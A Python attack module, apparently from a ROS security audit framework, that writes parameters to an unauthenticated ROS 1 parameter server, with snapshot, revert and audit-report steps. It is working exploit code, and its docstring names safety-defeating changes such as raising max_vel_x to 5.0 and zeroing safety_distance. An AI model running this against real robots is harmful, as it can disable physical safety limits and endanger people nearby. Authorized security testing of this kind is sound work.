"""
ros1_param_set: writes a parameter to the ROS 1 parameter server.

The ROS 1 parameter server runs in the rosmaster and does NOT require
authentication to read (getParam) or write (setParam). It is the only
persistent and silent vector in the catalog: unlike inject/publish,
the change is stored and affects any node that reads the
parameter again. Example impact: max_vel_x 0.5→5.0 (robot at maximum speed),
safety_distance 0.3→0.0 (no safety distance).

ROS 1 parameters are global (not per-node), so there is no need for
target_node: param_name is sufficient (absolute path, e.g. /move_base/max_vel_x).
"""
from __future__ import annotations

import json

from rosario_contracts import (
    AttackModule,
    AuditReportSchema,
    Finding,
    Severity,
    TargetParams,
    xmlrpc_proxy,
)

CALLER_ID = "/rosario_param_set"


def infer_value(raw: str):
    """Infer the value type from its string representation: bool/int/float/str."""
    s = raw.strip()
    low = s.lower()
    if low in ("true", "false"):
        return low == "true"
    try:
        return int(s)
    except ValueError:
        pass
    try:
        return float(s)
    except ValueError:
        pass
    return raw


class ROS1ParamSetModule(AttackModule):
    MODULE_NAME = "ros1_param_set"
    ROS_VERSION = "1"
    PHASE = "exploit"
    DEFAULT_DURATION = 5
    DESCRIPTION = (
        "Writes a parameter to the ROS 1 parameter server without authentication. "
        "Persistent vector: the change is stored and affects nodes "
        "that read the parameter again."
    )
    REQUIRED_PARAMS = ["param_name", "param_value"]
    OPTIONAL_PARAMS: list[str] = []

    def validate_params(self, params: TargetParams) -> None:
        if not params.master_uri:
            raise ValueError("Required parameter 'master_uri'")
        if not params.param_name:
            raise ValueError("Required parameter 'param_name' (ej: /move_base/max_vel_x)")
        if params.param_value is None:
            raise ValueError("Required parameter 'param_value'")

    def snapshot(self, params: TargetParams) -> dict | None:
        """Save the parameter's previous value so it can be restored."""
        master = xmlrpc_proxy(params.master_uri)
        try:
            code, _, old = master.getParam(CALLER_ID, params.param_name)
            return {"param_name": params.param_name, "existed": code == 1, "old_value": old if code == 1 else None}
        except Exception:
            return {"param_name": params.param_name, "existed": False, "old_value": None}

    def revert(self, snapshot: dict, params: TargetParams) -> str:
        master = xmlrpc_proxy(params.master_uri)
        pname = snapshot.get("param_name") or params.param_name
        if snapshot.get("existed"):
            master.setParam(CALLER_ID, pname, snapshot["old_value"])
            return f"{pname} restaurado a {snapshot['old_value']!r}"
        try:
            master.deleteParam(CALLER_ID, pname)
        except Exception:
            pass
        return f"{pname} deleted (it did not exist before the attack)"

    def run(self, params: TargetParams) -> AuditReportSchema:
        master = xmlrpc_proxy(params.master_uri)
        pname = params.param_name
        new_value = infer_value(params.param_value)
        self.log.info(f"Connecting to parameter server at {params.master_uri}")

        # Previous value (may not exist).
        try:
            code, _, old_value = master.getParam(CALLER_ID, pname)
            old_repr = old_value if code == 1 else "<did not exist>"
        except Exception:
            old_repr = "<did not exist>"

        # Write.
        try:
            sc, smsg, _ = master.setParam(CALLER_ID, pname, new_value)
        except Exception as e:
            raise RuntimeError(f"setParam failed: {e}")
        if sc != 1:
            raise RuntimeError(f"setParam returned code {sc}: {smsg}")
        self.log.info(f"setParam('{pname}', {new_value!r}) → ok")

        # Verification: read it back.
        confirmed = False
        try:
            vc, _, readback = master.getParam(CALLER_ID, pname)
            confirmed = vc == 1 and readback == new_value
        except Exception:
            readback = "<readback error>"

        if confirmed:
            self.log.success(f"Verificado: '{pname}' = {readback!r}")
        else:
            self.log.warning(f"Write not verified: readback returned {readback!r}")

        finding = Finding(
            title=f"Parameter {pname} changed without authentication",
            description=(
                f"Parameter '{pname}' was changed from {old_repr!r} to {new_value!r} via setParam() "
                f"on the rosmaster without credentials. Any node that reads this parameter again will adopt "
                f"the injected value."
            ),
            evidence=f"old={old_repr!r} | new={new_value!r} | readback={readback!r} | confirmed={confirmed}",
            severity=Severity.HIGH,
            confidence="confirmed" if confirmed else "potential",
        )

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=Severity.HIGH,
            summary=f"Parameter {pname} written: {old_repr!r} → {new_value!r} ({'verified' if confirmed else 'unverified'}).",
            findings=[finding],
            raw_output=json.dumps(
                {"param_name": pname, "old": str(old_repr), "new": str(new_value),
                 "readback": str(readback), "confirmed": confirmed},
                indent=2, ensure_ascii=False,
            ),
            success=True,
        )
